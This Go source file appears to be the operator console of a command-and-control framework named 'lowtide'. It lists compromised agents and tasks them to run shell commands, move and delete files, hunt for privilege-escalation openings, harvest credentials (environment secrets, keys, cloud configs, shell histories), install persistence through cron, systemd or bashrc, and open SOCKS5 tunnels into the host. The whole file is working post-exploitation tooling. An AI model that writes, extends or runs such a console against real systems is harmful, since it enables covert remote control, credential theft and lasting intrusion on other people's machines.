package op

import (
	"bufio"
	"context"
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"fmt"
	"os"
	"path/filepath"
	"sort"
	"strconv"
	"strings"
	"time"

	"github.com/mrofcodyx/lowtide/internal/proto"
)

const helpText = `agents                             list agents
use <id|#index>                    select an agent
info                               details of the selected agent
run <command>                      run a shell command
sysinfo                            host, kernel, memory, interfaces, listen sockets
ps [filter]                        process list
ls <path>                          directory listing
cat <path>                         print a text file (binary is noted, not dumped)
get <remote> [local]               download a file (sha256 verified)
put <local> <remote> [--mode 0755] upload a file
rm [-r] <path>                     remove a file (or tree with -r)
recon                              suid, caps, cron, writable paths, ssh, env secrets
creds                              env secrets, keys, cloud configs, histories
persist <install|remove|status> [--method cron|systemd|bashrc] [--name NAME]
socks <port> | socks stop          local SOCKS5 proxy through the selected agent
sleep <duration>                   change the agent long-poll hold time
kill                               stop the selected agent
exit                               leave the console
`

type session struct {
	c           *Client
	agent       string
	agentLabel  string
	proxies     map[int]*SocksProxy
	interactive bool
}

func REPL(c *Client) int {
	interactive := false
	if fi, err := os.Stdin.Stat(); err == nil && fi.Mode()&os.ModeCharDevice != 0 {
		interactive = true
	}
	s := &session{c: c, proxies: map[int]*SocksProxy{}, interactive: interactive}
	if interactive {
		fmt.Printf("lowtide console — %s\n", c.cfg.Server)
		fmt.Println("type help for commands")
	}
	sc := bufio.NewScanner(os.Stdin)
	sc.Buffer(make([]byte, 64*1024), 1024*1024)
	for {
		if interactive {
			fmt.Print(s.prompt())
		}
		if !sc.Scan() {
			break
		}
		line := strings.TrimSpace(sc.Text())
		if line == "" || strings.HasPrefix(line, "#") {
			continue
		}
		fields := strings.Fields(line)
		cmd := fields[0]
		rest := strings.TrimSpace(strings.TrimPrefix(line, cmd))
		if cmd == "exit" || cmd == "quit" {
			break
		}
		if err := s.dispatch(cmd, rest, fields); err != nil {
			fmt.Println("! " + err.Error())
		}
	}
	for port, p := range s.proxies {
		p.Close()
		delete(s.proxies, port)
	}
	return 0
}

func (s *session) prompt() string {
	if s.agent == "" {
		return "lowtide> "
	}
	return "lowtide[" + s.agentLabel + "]> "
}

func (s *session) need() (string, error) {
	if s.agent == "" {
		return "", fmt.Errorf("no agent selected — run 'agents' then 'use <id|#index>'")
	}
	return s.agent, nil
}

func (s *session) task(typ string, args map[string]any, wait time.Duration) (proto.Result, error) {
	id, err := s.need()
	if err != nil {
		return proto.Result{}, err
	}
	ctx, cancel := context.WithTimeout(context.Background(), wait+15*time.Second)
	defer cancel()
	return s.c.Do(ctx, id, typ, args, wait)
}

func (s *session) dispatch(cmd, rest string, fields []string) error {
	switch cmd {
	case "help", "?":
		fmt.Print(helpText)
	case "agents":
		return s.showAgents()
	case "use":
		if len(fields) < 2 {
			return fmt.Errorf("usage: use <id|#index>")
		}
		return s.useAgent(fields[1])
	case "info":
		return s.showAgentDetail()
	case "run":
		if rest == "" {
			return fmt.Errorf("usage: run <command>")
		}
		res, err := s.task("exec", map[string]any{"cmd": rest, "timeout": "60s"}, 90*time.Second)
		if err != nil {
			return err
		}
		printResult(res)
	case "sysinfo":
		res, err := s.task("sysinfo", nil, 30*time.Second)
		if err != nil {
			return err
		}
		printResult(res)
	case "ps":
		res, err := s.task("ps", nil, 30*time.Second)
		if err != nil {
			return err
		}
		if res.Error != "" {
			printResult(res)
			return nil
		}
		filter := ""
		if len(fields) > 1 {
			filter = strings.ToLower(strings.Join(fields[1:], " "))
		}
		for i, line := range strings.Split(res.Stdout, "\n") {
			if i == 0 || filter == "" || strings.Contains(strings.ToLower(line), filter) {
				fmt.Println(line)
			}
		}
	case "ls":
		path := rest
		if path == "" {
			path = "."
		}
		res, err := s.task("ls", map[string]any{"path": path}, 30*time.Second)
		if err != nil {
			return err
		}
		printResult(res)
	case "cat":
		if rest == "" {
			return fmt.Errorf("usage: cat <path>")
		}
		res, err := s.task("cat", map[string]any{"path": rest}, 30*time.Second)
		if err != nil {
			return err
		}
		printResult(res)
	case "get":
		if len(fields) < 2 {
			return fmt.Errorf("usage: get <remote> [local]")
		}
		return s.getFile(fields[1], localOr(fields, 2, filepath.Base(fields[1])))
	case "put":
		if len(fields) < 3 {
			return fmt.Errorf("usage: put <local> <remote> [--mode 0755]")
		}
		mode := "0644"
		for i := 2; i < len(fields); i++ {
			if fields[i] == "--mode" && i+1 < len(fields) {
				mode = fields[i+1]
			} else if strings.HasPrefix(fields[i], "--mode=") {
				mode = strings.TrimPrefix(fields[i], "--mode=")
			}
		}
		return s.putFile(fields[1], fields[2], mode)
	case "rm":
		rec := false
		target := ""
		for _, f := range fields[1:] {
			if f == "-r" || f == "--recursive" {
				rec = true
			} else {
				target = f
			}
		}
		if target == "" {
			return fmt.Errorf("usage: rm [-r] <path>")
		}
		res, err := s.task("rm", map[string]any{"path": target, "recursive": rec}, 30*time.Second)
		if err != nil {
			return err
		}
		printResult(res)
	case "recon":
		res, err := s.task("recon", nil, 120*time.Second)
		if err != nil {
			return err
		}
		printResult(res)
	case "creds":
		res, err := s.task("creds", nil, 60*time.Second)
		if err != nil {
			return err
		}
		printResult(res)
	case "persist":
		return s.persist(rest)
	case "socks":
		return s.socks(fields)
	case "sleep":
		if rest == "" {
			return fmt.Errorf("usage: sleep <duration> e.g. 5s")
		}
		d, err := time.ParseDuration(rest)
		if err != nil {
			return err
		}
		res, err := s.task("sleep", map[string]any{"duration": d.String()}, 30*time.Second)
		if err != nil {
			return err
		}
		printResult(res)
	case "kill":
		id, err := s.need()
		if err != nil {
			return err
		}
		res, err := s.task("kill", nil, 10*time.Second)
		if err != nil {
			return err
		}
		printResult(res)
		fmt.Printf("agent %s signalled\n", id)
		s.agent, s.agentLabel = "", ""
	default:
		return fmt.Errorf("unknown command %q — type help", cmd)
	}
	return nil
}

func localOr(fields []string, idx int, def string) string {
	if len(fields) > idx && fields[idx] != "" {
		return fields[idx]
	}
	return def
}

func (s *session) showAgents() error {
	ctx, cancel := context.WithTimeout(context.Background(), 15*time.Second)
	defer cancel()
	agents, err := s.c.Agents(ctx)
	if err != nil {
		return err
	}
	if len(agents) == 0 {
		fmt.Println("no agents yet")
		return nil
	}
	sort.Slice(agents, func(i, j int) bool { return agents[i].Hostname < agents[j].Hostname })
	fmt.Printf("%3s %-18s %-20s %-8s %-13s %-9s %-6s %s\n", "#", "ID", "HOST", "USER", "OS/ARCH", "LAST", "STATE", "Q")
	for i, a := range agents {
		state := "offline"
		if a.Online {
			state = "online"
		}
		mark := " "
		if a.ID == s.agent {
			mark = "*"
		}
		fmt.Printf("%2d%s %-18s %-20s %-8s %-13s %-9s %-6s %d\n",
			i+1, mark, a.ID, trunc(a.Hostname, 20), a.User, a.OS+"/"+a.Arch,
			time.Since(a.Last).Round(time.Second).String(), state, a.Tasks)
	}
	return nil
}

func (s *session) useAgent(sel string) error {
	ctx, cancel := context.WithTimeout(context.Background(), 15*time.Second)
	defer cancel()
	agents, err := s.c.Agents(ctx)
	if err != nil {
		return err
	}
	sort.Slice(agents, func(i, j int) bool { return agents[i].Hostname < agents[j].Hostname })
	if len(agents) == 0 {
		return fmt.Errorf("no agents connected")
	}
	if n, err := strconv.Atoi(strings.TrimPrefix(sel, "#")); err == nil {
		if n < 1 || n > len(agents) {
			return fmt.Errorf("index %d out of range (1..%d)", n, len(agents))
		}
		a := agents[n-1]
		s.agent, s.agentLabel = a.ID, a.Hostname
		fmt.Printf("selected %s (%s %s@%s/%s)\n", a.ID, a.Hostname, a.User, a.OS, a.Arch)
		return nil
	}
	var match []proto.AgentSummary
	for _, a := range agents {
		if strings.HasPrefix(a.ID, sel) {
			match = append(match, a)
		}
	}
	if len(match) == 0 {
		return fmt.Errorf("no agent id starts with %q", sel)
	}
	if len(match) > 1 {
		return fmt.Errorf("ambiguous id %q (%d matches)", sel, len(match))
	}
	a := match[0]
	s.agent, s.agentLabel = a.ID, a.Hostname
	fmt.Printf("selected %s (%s %s@%s/%s)\n", a.ID, a.Hostname, a.User, a.OS, a.Arch)
	return nil
}

func (s *session) showAgentDetail() error {
	if s.agent == "" {
		return fmt.Errorf("no agent selected")
	}
	ctx, cancel := context.WithTimeout(context.Background(), 15*time.Second)
	defer cancel()
	agents, err := s.c.Agents(ctx)
	if err != nil {
		return err
	}
	for _, a := range agents {
		if a.ID != s.agent {
			continue
		}
		fmt.Printf("id       %s\n", a.ID)
		fmt.Printf("host     %s\n", a.Hostname)
		fmt.Printf("user     %s (uid %d)\n", a.User, a.UID)
		fmt.Printf("platform %s/%s kernel %s\n", a.OS, a.Arch, a.Kernel)
		fmt.Printf("pid      %d\n", a.PID)
		fmt.Printf("first    %s\n", a.First.Format("2006-01-02 15:04:05"))
		fmt.Printf("last     %s (%s ago)\n", a.Last.Format("2006-01-02 15:04:05"), time.Since(a.Last).Round(time.Second))
		fmt.Printf("pending  %d tasks, %d tunnels\n", a.Tasks, a.Tunnels)
		return nil
	}
	return fmt.Errorf("agent %s is gone", s.agent)
}

func printResult(res proto.Result) {
	if res.Error != "" {
		fmt.Println("! " + res.Error)
	}
	if res.Stdout != "" {
		fmt.Print(res.Stdout)
		if !strings.HasSuffix(res.Stdout, "\n") {
			fmt.Println()
		}
	}
	if res.Stderr != "" {
		fmt.Println("stderr: " + res.Stderr)
	}
	if res.Data != nil {
		if code, ok := res.Data["exit"]; ok {
			if fmt.Sprint(code) != "0" {
				fmt.Printf("[exit %v]\n", code)
			}
		}
		if trunc, ok := res.Data["truncated"].(bool); ok && trunc {
			fmt.Println("[output truncated]")
		}
	}
}

func (s *session) getFile(remote, local string) error {
	res, err := s.task("get", map[string]any{"path": remote}, 90*time.Second)
	if err != nil {
		return err
	}
	if res.Error != "" {
		return fmt.Errorf("%s", res.Error)
	}
	b64 := proto.ArgString(res.Data, "data")
	data, derr := base64.StdEncoding.DecodeString(b64)
	if derr != nil {
		return fmt.Errorf("bad base64 from agent")
	}
	sum := sha256.Sum256(data)
	got := hex.EncodeToString(sum[:])
	want := proto.ArgString(res.Data, "sha256")
	if want != "" && want != got {
		return fmt.Errorf("sha256 mismatch: local %s agent %s", got, want)
	}
	if err := os.WriteFile(local, data, 0o644); err != nil {
		return err
	}
	fmt.Printf("saved %s (%d bytes, sha256 %s)\n", local, len(data), got[:16]+"...")
	return nil
}

func (s *session) putFile(local, remote, mode string) error {
	data, err := os.ReadFile(local)
	if err != nil {
		return err
	}
	if len(data) > 32<<20 {
		return fmt.Errorf("file exceeds 32 MiB transfer cap")
	}
	args := map[string]any{
		"path": remote, "data": base64.StdEncoding.EncodeToString(data),
		"mode": mode, "name": filepath.Base(local),
	}
	res, err := s.task("put", args, 90*time.Second)
	if err != nil {
		return err
	}
	printResult(res)
	return nil
}

func (s *session) persist(rest string) error {
	toks := strings.Fields(rest)
	op := "status"
	if len(toks) > 0 && !strings.HasPrefix(toks[0], "-") {
		op = toks[0]
		toks = toks[1:]
	}
	args := map[string]any{"op": op}
	for i := 0; i < len(toks); i++ {
		t := toks[i]
		var k, v string
		if strings.HasPrefix(t, "--") {
			if eq := strings.IndexByte(t, '='); eq > 0 {
				k, v = t[2:eq], t[eq+1:]
			} else if i+1 < len(toks) {
				k, v = t[2:], toks[i+1]
				i++
			}
		}
		switch k {
		case "method":
			args["method"] = v
		case "name":
			args["name"] = v
		}
	}
	res, err := s.task("persist", args, 45*time.Second)
	if err != nil {
		return err
	}
	printResult(res)
	return nil
}

func (s *session) socks(fields []string) error {
	if len(fields) < 2 {
		return fmt.Errorf("usage: socks <port> | socks stop")
	}
	if fields[1] == "stop" {
		n := 0
		for port, p := range s.proxies {
			p.Close()
			delete(s.proxies, port)
			n++
		}
		fmt.Printf("stopped %d proxy(ies)\n", n)
		return nil
	}
	id, err := s.need()
	if err != nil {
		return err
	}
	port, err := strconv.Atoi(fields[1])
	if err != nil || port < 1 || port > 65535 {
		return fmt.Errorf("bad port %q", fields[1])
	}
	bind := fmt.Sprintf("127.0.0.1:%d", port)
	p, err := s.c.StartSocks(id, bind)
	if err != nil {
		return err
	}
	s.proxies[port] = p
	fmt.Printf("socks5 listening on %s via %s\n", p.Addr(), id)
	return nil
}

func trunc(s string, n int) string {
	if len(s) <= n {
		return s
	}
	return s[:n-3] + "..."
}
